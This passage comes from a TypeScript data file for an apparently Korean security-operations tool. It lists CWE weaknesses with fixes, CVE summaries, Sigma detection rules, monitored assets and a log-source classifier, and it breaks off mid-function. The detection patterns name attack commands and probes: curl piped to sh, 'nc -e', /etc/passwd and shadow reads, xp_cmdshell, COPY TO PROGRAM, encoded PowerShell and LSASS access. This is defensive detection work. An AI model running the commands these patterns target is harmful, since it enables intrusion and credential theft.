    devsecopsGate: 'API Gateway Auth Policy Audit + DAST Auth Check',
    codeExampleFix: 'if (!verifiedSession || verifiedSession.exp < Date.now() / 1000) return res.status(401).end();',
    cveIds: ['CVE-2023-22515', 'CVE-2023-23397'],
  },
  {
    id: 'CWE-347',
    name: 'Improper Verification of Cryptographic Signature',
    nameKo: '암호화 서명 검증 결함',
    category: 'Cryptography',
    descriptionKo: 'JWT 토큰이나 아티팩트 서명의 알고리즘·공개키 검증을 엄격히 수행하지 않습니다.',
    remediationKo: 'JWT 검증 시 허용 알고리즘(RS256/ES256)을 명시적으로 고정하고 alg:none을 거부합니다.',
    devsecopsGate: 'SAST JWT Algorithm Check + Cosign Admission Verify',
    codeExampleFix: 'jwt.verify(token, publicKey, { algorithms: ["RS256"], issuer: "auth.internal" });',
    cveIds: ['CVE-2023-4966'],
  },
  {
    id: 'CWE-250',
    name: 'Execution with Unnecessary Privileges',
    nameKo: '불필요한 고권한 실행 (Root 컨테이너)',
    category: 'Privilege',
    descriptionKo: '컨테이너나 데몬이 최소 권한이 아닌 root 또는 privileged 모드로 실행됩니다.',
    remediationKo: 'runAsNonRoot: true, allowPrivilegeEscalation: false, readOnlyRootFilesystem: true 및 drop ALL capabilities를 적용합니다.',
    devsecopsGate: 'Kyverno / OPA Gatekeeper Pod Security Standards',
    codeExampleFix: 'securityContext:\n  runAsNonRoot: true\n  allowPrivilegeEscalation: false\n  capabilities: { drop: ["ALL"] }',
    cveIds: ['CVE-2024-21626', 'CVE-2019-5736'],
  },
  {
    id: 'CWE-269',
    name: 'Improper Privilege Management',
    nameKo: '부적절한 권한 및 RBAC 관리',
    category: 'Privilege',
    descriptionKo: 'IAM 역할이나 K8s ClusterRole에 와일드카드(*) 권한이 부여되어 권한 남용이 가능합니다.',
    remediationKo: '최소 권한 원칙에 따라 리소스 ARN과 Action을 명시적으로 제한하고 CI/CD에서 IAM Access Analyzer를 실행합니다.',
    devsecopsGate: 'Checkov / tfsec IAM Wildcard Check',
    codeExampleFix: 'Action: ["s3:GetObject"], Resource: ["arn:aws:s3:::prod-assets-bucket/*"]',
    cveIds: ['CVE-2023-22515'],
  },
  {
    id: 'CWE-502',
    name: 'Deserialization of Untrusted Data',
    nameKo: '신뢰할 수 없는 데이터 역직렬화',
    category: 'Injection',
    descriptionKo: '외부에서 수신한 바이너리/YAML 직렬화 데이터를 타입 제한 없이 복원하여 원격 코드 실행이 발생합니다.',
    remediationKo: '순수 JSON 데이터 포맷으로 전환하고 불가피한 경우 엄격한 클래스 Allowlist(ObjectInputFilter)를 적용합니다.',
    devsecopsGate: 'SCA (Snyk/Trivy) + SAST Deserialization Rule',
    codeExampleFix: 'const data = yaml.load(rawInput, { schema: yaml.JSON_SCHEMA });',
    cveIds: ['CVE-2021-44228', 'CVE-2022-22965'],
  },
  {
    id: 'CWE-22',
    name: 'Path Traversal',
    nameKo: '경로 탐색 취약점',
    category: 'File Access',
    descriptionKo: '파일 경로에 ../ 등이 포함되어 허용 디렉터리 밖의 파일에 접근합니다.',
    remediationKo: 'path.resolve() 후 기준 디렉터리 접두어 일치 여부를 검증하고 파일명을 UUID로 매핑합니다.',
    devsecopsGate: 'Semgrep path-traversal rule',
    codeExampleFix: 'const resolved = path.resolve(BASE_DIR, safeName); if (!resolved.startsWith(BASE_DIR + path.sep)) throw Error();',
    cveIds: ['CVE-2024-21626'],
  },
  {
    id: 'CWE-200',
    name: 'Exposure of Sensitive Information',
    nameKo: '민감 정보 및 시크릿 노출',
    category: 'Data Exposure',
    descriptionKo: '환경 변수, 에러 스택, 내부 메타데이터가 외부 응답이나 로그에 노출됩니다.',
    remediationKo: '프로덕션 오류 응답 마스킹, 비밀 관리 시스템(Vault/Secrets Manager) 연동 및 마스킹 로거를 적용합니다.',
    devsecopsGate: 'Gitleaks / TruffleHog Pre-commit Hook',
    codeExampleFix: 'res.status(500).json({ error: "Internal Server Error", traceId });',
    cveIds: ['CVE-2023-4966'],
  },
  {
    id: 'CWE-494',
    name: 'Download of Code Without Integrity Check',
    nameKo: '무결성 검증 없는 코드/패키지 다운로드',
    category: 'Supply Chain',
    descriptionKo: '해시·서명 검증 없이 외부 아티팩트나 curl | bash 스크립트를 실행합니다.',
    remediationKo: 'Lockfile 해시 고정, SBOM 생성, Sigstore Cosign 서명 검증을 CI/CD 게이트에 통합합니다.',
    devsecopsGate: 'Syft SBOM + Cosign Verify in GitHub Actions',
    codeExampleFix: 'cosign verify --key cosign.pub ghcr.io/org/api-service@sha256:...',
    cveIds: ['CVE-2024-3094'],
  },
  {
    id: 'CWE-94',
    name: 'Improper Control of Generation of Code',
    nameKo: '동적 코드 생성 제어 미흡',
    category: 'Injection',
    descriptionKo: '외부 입력이 템플릿 엔진이나 표현식 평가기로 전달되어 임의 코드가 실행됩니다.',
    remediationKo: 'eval/Function 생성자 및 비샌드박스 템플릿 표현식 평가를 제거합니다.',
    devsecopsGate: 'SAST Code Injection Rule',
    codeExampleFix: 'Use static template binding without user-supplied expression evaluation.',
    cveIds: ['CVE-2021-44228', 'CVE-2022-22965'],
  },
  {
    id: 'CWE-434',
    name: 'Unrestricted Upload of File with Dangerous Type',
    nameKo: '위험한 형식의 파일 업로드 허용',
    category: 'File Access',
    descriptionKo: '실행 가능한 웹셸이나 악성 스크립트 업로드를 차단하지 않아 서버에서 코드가 실행됩니다.',
    remediationKo: '매직 바이트 검증, 허용 확장자 화이트리스트, 별도 비실행 오브젝트 스토리지(S3) 격리 저장을 적용합니다.',
    devsecopsGate: 'DAST File Upload Probe + S3 Bucket Policy',
    codeExampleFix: 'Store uploads outside webroot with random UUID keys and Content-Disposition: attachment.',
    cveIds: [],
  },
  {
    id: 'CWE-307',
    name: 'Improper Restriction of Excessive Authentication Attempts',
    nameKo: '과도한 인증 시도 제한 미흡',
    category: 'Authentication',
    descriptionKo: '로그인/토큰 엔드포인트에 속도 제한이 없어 무차별 대입이 가능합니다.',
    remediationKo: 'IP+계정 단위 Sliding Window Rate Limiter 및 점진적 지연/CAPTCHA를 적용합니다.',
    devsecopsGate: 'API Gateway Rate-Limit Policy Test',
    codeExampleFix: 'rateLimit({ windowMs: 60_000, max: 10, keyGenerator: (req) => req.body.email });',
    cveIds: [],
  },
  {
    id: 'CWE-732',
    name: 'Incorrect Permission Assignment for Critical Resource',
    nameKo: '중요 리소스의 부적절한 접근 권한',
    category: 'Privilege',
    descriptionKo: '설정 파일, Cron 스크립트, S3 버킷 등에 과도한 쓰기/읽기 권한이 설정되어 있습니다.',
    remediationKo: 'chmod 600/750 강제, K8s ConfigMap/Secret 최소 Namespace 격리를 적용합니다.',
    devsecopsGate: 'Trivy Misconfiguration Scan',
    codeExampleFix: 'chmod 0600 /etc/app/secrets.env && chown appuser:appgroup /etc/app/secrets.env',
    cveIds: [],
  },
  {
    id: 'CWE-798',
    name: 'Use of Hard-coded Credentials',
    nameKo: '하드코딩된 자격 증명 사용',
    category: 'Authentication',
    descriptionKo: '소스코드나 컨테이너 이미지에 API 키, DB 비밀번호가 평문으로 포함되어 있습니다.',
    remediationKo: 'Git 저장소에서 비밀을 즉시 회전·제거하고 KMS/Vault 기반 동적 시크릿 주입을 사용합니다.',
    devsecopsGate: 'Gitleaks CI Secret Scan',
    codeExampleFix: 'const dbPass = await secretsManager.getSecretValue("prod/core-db");',
    cveIds: [],
  },
  {
    id: 'CWE-306',
    name: 'Missing Authentication for Critical Function',
    nameKo: '중요 기능에 대한 인증 누락',
    category: 'Authentication',
    descriptionKo: '관리자 엔드포인트나 내부 Actuator/Metrics 경로가 인증 없이 노출됩니다.',
    remediationKo: 'Default-Deny 인증 미들웨어와 내부 관리 포트 네트워크 분리를 적용합니다.',
    devsecopsGate: 'OpenAPI Security Schema Linter',
    codeExampleFix: 'app.use("/admin", requireAuth, requireRole("secops-admin"));',
    cveIds: ['CVE-2023-22515'],
  },
];

export const CVE_RECORDS: CveRecord[] = [
  {
    id: 'CVE-2021-44228',
    title: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    cvss: 10.0,
    severity: 'critical',
    cweId: 'CWE-502',
    affectedComponent: 'log4j-core 2.0-beta9 ~ 2.14.1',
    summaryKo: 'JNDI Lookup 처리 결함으로 원격 LDAP 서버에서 악성 클래스를 역직렬화하여 원격 코드 실행 유발',
  },
  {
    id: 'CVE-2024-21626',
    title: 'runc Container Breakout via File Descriptor Leak',
    cvss: 8.6,
    severity: 'high',
    cweId: 'CWE-22',
    affectedComponent: 'runc <= 1.1.11 / Kubernetes Nodes',
    summaryKo: '컨테이너 WORKDIR 설정 및 파일 디스크립터 누수를 악용해 호스트 파일시스템 탈출',
  },
  {
    id: 'CVE-2023-34362',
    title: 'MOVEit Transfer SQL Injection RCE',
    cvss: 9.8,
    severity: 'critical',
    cweId: 'CWE-89',
    affectedComponent: 'Web API / SQL Backend',
    summaryKo: '비인증 HTTP 요청을 통한 SQL 인젝션으로 DB 탈취 및 웹셸 업로드로 이어진 대규모 공급망 침해 사례',
  },
  {
    id: 'CVE-2023-22515',
    title: 'Broken Access Control & Privilege Escalation',
    cvss: 9.8,
    severity: 'critical',
    cweId: 'CWE-306',
    affectedComponent: 'Web Admin Setup Endpoint',
    summaryKo: '인증 우회를 통해 외부 공격자가 관리자 계정을 신규 생성하고 시스템을 장악한 취약점',
  },
  {
    id: 'CVE-2023-4966',
    title: 'Citrix Bleed Buffer Over-read Session Hijacking',
    cvss: 9.4,
    severity: 'critical',
    cweId: 'CWE-200',
    affectedComponent: 'Edge Gateway / Session Memory',
    summaryKo: '메모리 경계 초과 읽기로 유효한 세션 토큰을 노출시켜 MFA 없이 인증 우회 허용',
  },
  {
    id: 'CVE-2021-26855',
    title: 'Server-Side Request Forgery (ProxyLogon)',
    cvss: 9.8,
    severity: 'critical',
    cweId: 'CWE-918',
    affectedComponent: 'Reverse Proxy / Internal Backend',
    summaryKo: 'SSRF를 통해 내부 관리 백엔드에 비인증 요청을 전달하고 웹셸 업로드로 연계된 취약점',
  },
  {
    id: 'CVE-2024-3094',
    title: 'XZ Utils Supply Chain Backdoor',
    cvss: 10.0,
    severity: 'critical',
    cweId: 'CWE-494',
    affectedComponent: 'liblzma 5.6.0 ~ 5.6.1 / OpenSSH',
    summaryKo: '오픈소스 빌드 타르볼에 은닉된 악성 코드가 SSH 인증 과정을 후킹해 원격 코드 실행 허용',
  },
  {
    id: 'CVE-2022-22965',
    title: 'Spring Framework Data Binding RCE (Spring4Shell)',
    cvss: 9.8,
    severity: 'critical',
    cweId: 'CWE-94',
    affectedComponent: 'Spring MVC on JDK 9+',
    summaryKo: 'ClassLoader 속성에 대한 데이터 바인딩 조작을 통해 웹 루트에 악성 JSP 파일 기록',
  },
];

export const SIGMA_RULES: SigmaRule[] = [
  {
    id: 'SIG-WAF-001',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'SQL Injection Union/Boolean Probe in WAF HTTP Payload',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    level: 'high',
    attackId: 'T1190',
    capecId: 'CAPEC-66',
    cweId: 'CWE-89',
    patterns: ['union\\s+select', 'or\\s+1=1', 'sleep\\(\\d+\\)', 'information_schema'],
    descriptionKo: 'WAF 요청 파라미터 내 SQL 인젝션 구문(UNION SELECT, Time-based sleep 등) 탐지',
    yamlSnippet: `title: WAF SQL Injection Pattern\nid: sig-waf-001\nlogsource:\n  category: webserver\ndetection:\n  selection:\n    cs-uri-query|re: '(?i)(union\\s+select|information_schema|sleep\\(\\d+\\))'\n  condition: selection\ntags:\n  - attack.initial_access\n  - attack.t1190\n  - capec.66`,
  },
  {
    id: 'SIG-WAF-002',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'SSRF Cloud Metadata (169.254.169.254) Access Attempt',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    level: 'critical',
    attackId: 'T1552',
    capecId: 'CAPEC-664',
    cweId: 'CWE-918',
    patterns: ['169\\.254\\.169\\.254', 'metadata\\.google\\.internal', 'latest/meta-data/iam'],
    descriptionKo: '웹 요청 내 클라우드 인스턴스 메타데이터(IMDS) URL 호출 시도 탐지',
    yamlSnippet: `title: SSRF Cloud IMDS Probe\nid: sig-waf-002\ndetection:\n  selection:\n    request_body|contains:\n      - '169.254.169.254'\n      - 'metadata.google.internal'\ntags:\n  - attack.t1552\n  - capec.664`,
  },
  {
    id: 'SIG-LIN-003',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'Suspicious Shell Execution & Ingress Tool Download',
    sourceType: 'Linux-Audit',
    deviceCategory: '서버/클라우드',
    level: 'critical',
    attackId: 'T1059',
    capecId: 'CAPEC-88',
    cweId: 'CWE-78',
    patterns: ['curl\\s+.*\\|\\s*(ba)?sh', '/bin/(ba)?sh\\s+-c', 'nc\\s+-e', 'wget\\s+http'],
    descriptionKo: '웹/컨테이너 프로세스 하위의 비정상 셸 실행 및 외부 스크립트 파이프 실행 탐지',
    yamlSnippet: `title: Shell Pipe Execution\nid: sig-lin-003\nlogsource:\n  product: linux\n  service: auditd\ndetection:\n  selection:\n    CommandLine|re: '(curl.*\\|.*sh|/bin/sh -c|nc -e)'\ntags:\n  - attack.t1059\n  - capec.88`,
  },
  {
    id: 'SIG-K8S-004',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'Kubernetes Privileged Exec or HostPath Escape Attempt',
    sourceType: 'K8s-Audit',
    deviceCategory: '서버/클라우드',
    level: 'critical',
    attackId: 'T1611',
    capecId: 'CAPEC-233',
    cweId: 'CWE-250',
    patterns: ['pods/exec', 'privileged":true', 'nsenter', '/host/etc/shadow'],
    descriptionKo: 'Kubernetes Audit 로그 내 컨테이너 exec 실행 및 호스트 네임스페이스 탈출 시도 탐지',
    yamlSnippet: `title: K8s Container Escape & Exec\nid: sig-k8s-004\nlogsource:\n  product: kubernetes\n  service: audit\ndetection:\n  selection:\n    objectRef.subresource: 'exec'\n  keywords:\n    - 'nsenter'\n    - 'privileged'\ntags:\n  - attack.t1611\n  - capec.233`,
  },
  {
    id: 'SIG-CLD-005',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'CloudTrail Stolen IAM Role Lateral Access / S3 Enumeration',
    sourceType: 'CloudTrail',
    deviceCategory: '서버/클라우드',
    level: 'high',
    attackId: 'T1530',
    capecId: 'CAPEC-122',
    cweId: 'CWE-269',
    patterns: ['AssumeRole', 'GetSecretValue', 'ListBuckets', 'GetObject.*prod-customer'],
    descriptionKo: '비정상 외부 IP에서의 AWS AssumeRole 및 SecretsManager/S3 대량 조회 탐지',
    yamlSnippet: `title: CloudTrail Unusual Secret & S3 Access\nid: sig-cld-005\nlogsource:\n  product: aws\n  service: cloudtrail\ndetection:\n  selection:\n    eventName:\n      - 'GetSecretValue'\n      - 'AssumeRole'\n      - 'ListBuckets'\ntags:\n  - attack.t1530\n  - capec.122`,
  },
  {
    id: 'SIG-NGX-006',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'Path Traversal or Web Shell Upload Probe',
    sourceType: 'Nginx',
    deviceCategory: '서버/클라우드',
    level: 'medium',
    attackId: 'T1083',
    capecId: 'CAPEC-126',
    cweId: 'CWE-22',
    patterns: ['\\.\\./\\.\\./', '/etc/passwd', '\\.env', 'cmd=whoami', '\\.git/config'],
    descriptionKo: '웹 액세스 로그 내 디렉터리 탐색(../) 및 민감 파일(.env, /etc/passwd) 열람 시도 탐지',
    yamlSnippet: `title: Nginx Path Traversal & Sensitive File Probe\nid: sig-ngx-006\ndetection:\n  selection:\n    uri|contains:\n      - '../../'\n      - '/etc/passwd'\n      - '.env'\ntags:\n  - attack.t1083\n  - capec.126`,
  },
  {
    id: 'SIG-FW-007',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'NGFW / IPS Exploit Signature & Lateral Port Sweep',
    sourceType: 'Firewall/IPS',
    deviceCategory: '단일 보안장비',
    level: 'high',
    attackId: 'T1021',
    capecId: 'CAPEC-555',
    cweId: 'CWE-287',
    patterns: ['THREAT|vulnerability', 'IPS-ALERT', 'dst_port=(22|445|3389|5432)', 'action=allow.*threat'],
    descriptionKo: '차세대 방화벽(NGFW)/IPS의 내부망 원격 서비스 포트(SSH/SMB/DB) 침해 시그니처 탐지',
    yamlSnippet: `title: NGFW IPS Lateral Service Exploit\nid: sig-fw-007\nlogsource:\n  category: firewall\ndetection:\n  selection:\n    dst_port:\n      - 22\n      - 445\n      - 5432\n    threat_type: vulnerability\ntags:\n  - attack.lateral_movement\n  - attack.t1021\n  - capec.555`,
  },
  {
    id: 'SIG-NET-008',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'DNS Tunneling & Suspicious Outbound C2 Beaconing Flow',
    sourceType: 'Network-Flow',
    deviceCategory: '네트워크 장비',
    level: 'high',
    attackId: 'T1071',
    capecId: 'CAPEC-216',
    cweId: 'CWE-200',
    patterns: ['NXDOMAIN', 'TXT\\s+[a-z0-9]{24,}\\.', 'bytes_out=[5-9]\\d{6,}', 'NetFlow.*proto=UDP.*dport=53'],
    descriptionKo: '라우터/스위치 NetFlow 및 DNS 프록시에서 장문 서브도메인 DNS 터널링 및 대용량 C2 비콘 탐지',
    yamlSnippet: `title: Network DNS Tunneling & C2 Flow\nid: sig-net-008\nlogsource:\n  category: dns\ndetection:\n  selection:\n    qtype: TXT\n    query|re: '^[a-zA-Z0-9]{24,}\\.'\ntags:\n  - attack.command_and_control\n  - attack.t1071\n  - capec.216`,
  },
  {
    id: 'SIG-DB-009',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'Database Audit Bulk Dump, COPY PROGRAM & Privilege Grant',
    sourceType: 'DB-Audit',
    deviceCategory: '데이터베이스',
    level: 'critical',
    attackId: 'T1213',
    capecId: 'CAPEC-66',
    cweId: 'CWE-89',
    patterns: ['pg_shadow', 'COPY\\s+.*TO\\s+PROGRAM', 'xp_cmdshell', 'SELECT\\s+\\*\\s+FROM\\s+customer', 'GRANT\\s+SUPERUSER'],
    descriptionKo: 'PostgreSQL/MySQL/Oracle 감사 로그에서 중요 테이블 대량 추출, COPY TO PROGRAM RCE 및 권한 상승 탐지',
    yamlSnippet: `title: DB Audit Sensitive Dump & RCE\nid: sig-db-009\nlogsource:\n  product: postgresql\n  service: pgaudit\ndetection:\n  selection:\n    statement|contains:\n      - 'pg_shadow'\n      - 'TO PROGRAM'\n      - 'xp_cmdshell'\ntags:\n  - attack.collection\n  - attack.t1213\n  - capec.66`,
  },
  {
    id: 'SIG-WIN-010',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'Windows Event / Sysmon Encoded PowerShell & LSASS Access',
    sourceType: 'Windows-Event',
    deviceCategory: '서버/클라우드',
    level: 'critical',
    attackId: 'T1059',
    capecId: 'CAPEC-242',
    cweId: 'CWE-94',
    patterns: ['EventID=4688', 'powershell.*-enc', 'lsass\\.exe', 'EventID=4625'],
    descriptionKo: 'Windows 이벤트 로그(4688/4625) 및 Sysmon에서 난독화 PowerShell 실행 및 자격증명 덤프 탐지',
    yamlSnippet: `title: Windows Encoded PowerShell Execution\nid: sig-win-010\nlogsource:\n  product: windows\n  service: security\ndetection:\n  selection:\n    EventID: 4688\n    CommandLine|contains: '-enc'\ntags:\n  - attack.execution\n  - attack.t1059\n  - capec.242`,
  },
  {
    id: 'SIG-SIEM-011',
    // [F10] Sigma 스펙 관행 출처 메타데이터 — 저작자·라이선스·원본 저장소.
    // 매칭 화면(DetectionKillChainView)과 리포트(RiskReportView)에 작성자를 표시한다.
    author: 'ThreatGraph SecOps', // 규칙 저작자(사내 탐지엔진 팀)
    license: 'MIT', // 라이선스: 오픈소스(MIT) — public 저장소 정합성 결정(2026-12-29)
    source: 'https://github.com/kjh9171/cert_ThreatGraph-SecOps', // 규칙 원본 저장소
    title: 'SIEM CEF / Correlation Alert Forwarding (Multi-Source)',
    sourceType: 'SIEM-CEF',
    deviceCategory: 'SIEM 장비',
    level: 'high',
    attackId: 'T1078',
    capecId: 'CAPEC-115',
    cweId: 'CWE-287',
    patterns: ['CEF:0\\|', 'siem_correlation', 'Impossible Travel', 'Abnormal IAM Token'],
    descriptionKo: '통합 SIEM(Splunk/QRadar/Elastic)에서 수신된 CEF 포맷 상관경보 및 비정상 계정 위장 이벤트 정규화',
    yamlSnippet: `title: SIEM CEF Correlation Ingestion\nid: sig-siem-011\nlogsource:\n  category: siem\ndetection:\n  selection:\n    cef_header|startswith: 'CEF:0|'\ntags:\n  - attack.defense_evasion\n  - attack.t1078\n  - capec.115`,
  },
];

export const MONITORED_ASSETS: MonitoredAsset[] = [
  {
    id: 'asset-core-db',
    name: 'core-postgres-db',
    tier: 'Crown Jewel',
    criticalityWeight: 1.5,
    techStack: ['PostgreSQL 16', 'pgaudit', 'AWS RDS', 'KMS'],
    ownerTeam: 'Data Platform',
  },
  {
    id: 'asset-api-gw',
    name: 'api-gateway-prod',
    tier: 'Production Edge',
    criticalityWeight: 1.25,
    techStack: ['Cloudflare WAF', 'Nginx Ingress', 'Spring Boot 3'],
    ownerTeam: 'Core Backend',
  },
  {
    id: 'asset-eks-worker',
    name: 'eks-payment-worker',
    tier: 'Crown Jewel',
    criticalityWeight: 1.45,
    techStack: ['Kubernetes 1.30', 'Linux auditd', 'runc'],
    ownerTeam: 'Payment Squad',
  },
  {
    id: 'asset-edge-ngfw',
    name: 'edge-ngfw-ips-01',
    tier: 'Production Edge',
    criticalityWeight: 1.3,
    techStack: ['Palo Alto NGFW', 'Snort IPS', 'CEF Syslog'],
    ownerTeam: 'NetSec Ops',
  },
  {
    id: 'asset-core-switch',
    name: 'core-l3-switch-dns',
    tier: 'Internal Service',
    criticalityWeight: 1.15,
    techStack: ['Cisco IOS-XE', 'NetFlow v9', 'CoreDNS'],
    ownerTeam: 'Infra Network',
  },
  {
    id: 'asset-siem-hub',
    name: 'enterprise-siem-hub',
    tier: 'Internal Service',
    criticalityWeight: 1.2,
    techStack: ['Splunk / Elastic SIEM', 'CEF Collector', 'Sigma'],
    ownerTeam: 'SOC Engineering',
  },
  {
    id: 'asset-win-dc',
    name: 'win-ad-dc01',
    tier: 'Crown Jewel',
    criticalityWeight: 1.5,
    techStack: ['Windows Server 2022', 'Active Directory', 'Sysmon'],
    ownerTeam: 'IAM & Windows',
  },
  {
    id: 'asset-dev-sandbox',
    name: 'dev-staging-web',
    tier: 'Dev/Staging',
    // [P0] 전역 M_asset 하한(0.8)에 맞춘 시드값 — 0.7은 클램프에서 잘려 불일치를 유발한다.
    criticalityWeight: 0.8,
    techStack: ['React', 'Express', 'Redis'],
    ownerTeam: 'Frontend',
  },
];

export const DEVICE_CATEGORY_BY_SOURCE: Record<LogSourceType, DeviceCategory> = {
  WAF: '단일 보안장비',
  'Firewall/IPS': '단일 보안장비',
  'SIEM-CEF': 'SIEM 장비',
  'Network-Flow': '네트워크 장비',
  CloudTrail: '서버/클라우드',
  'K8s-Audit': '서버/클라우드',
  'Linux-Audit': '서버/클라우드',
  'Windows-Event': '서버/클라우드',
  Nginx: '서버/클라우드',
  'DB-Audit': '데이터베이스',
};

export function inferHeterogeneousSource(
  rawLine: string,
  forcedSource?: LogSourceType | 'auto-heterogeneous'
): {
  sourceType: LogSourceType;
  deviceCategory: DeviceCategory;
  deviceVendor: string;
  extractedTimestamp?: string;
  extractedIp?: string;
} {
  const ipMatch = rawLine.match(/\b(?:(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\b/);
  const isoTsMatch = rawLine.match(/\b20\d{2}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?Z?\b/);
  const extractedIp = ipMatch ? ipMatch[0] : undefined;
  const extractedTimestamp = isoTsMatch ? isoTsMatch[0].replace(' ', 'T') + (isoTsMatch[0].endsWith('Z') ? '' : 'Z') : undefined;

  if (forcedSource && forcedSource !== 'auto-heterogeneous') {
    return {
      sourceType: forcedSource,
      deviceCategory: DEVICE_CATEGORY_BY_SOURCE[forcedSource],
      deviceVendor: forcedSource,
      extractedTimestamp,
      extractedIp,
    };
  }

  const lower = rawLine.toLowerCase();

  if (rawLine.startsWith('CEF:') || lower.includes('splunk') || lower.includes('qradar') || lower.includes('siem_correlation')) {
    return {
      sourceType: 'SIEM-CEF',
      deviceCategory: 'SIEM 장비',
      deviceVendor: rawLine.includes('Palo Alto') ? 'SIEM (PaloAlto CEF)' : 'Enterprise SIEM',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('pgaudit') || lower.includes('pg_shadow') || lower.includes('to program') || lower.includes('xp_cmdshell') || lower.includes('mysql_audit') || lower.includes('select * from')) {
    return {
      sourceType: 'DB-Audit',
      deviceCategory: '데이터베이스',
      deviceVendor: lower.includes('mysql') ? 'MySQL Enterprise Audit' : 'PostgreSQL pgaudit',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('netflow') || lower.includes('cisco') || lower.includes('nxdomain') || lower.includes('dport=53') || lower.includes('bytes_out=')) {
    return {
      sourceType: 'Network-Flow',
      deviceCategory: '네트워크 장비',
      deviceVendor: lower.includes('cisco') ? 'Cisco IOS / NetFlow' : 'Core Switch & DNS',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('ips-alert') || lower.includes('pan-os') || lower.includes('fortigate') || lower.includes('threat|') || lower.includes('action=allow')) {
    return {
      sourceType: 'Firewall/IPS',
      deviceCategory: '단일 보안장비',
      deviceVendor: lower.includes('forti') ? 'FortiGate NGFW' : 'Palo Alto NGFW/IPS',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('eventid=') || lower.includes('powershell') || lower.includes('lsass.exe') || lower.includes('sysmon')) {
    return {
      sourceType: 'Windows-Event',
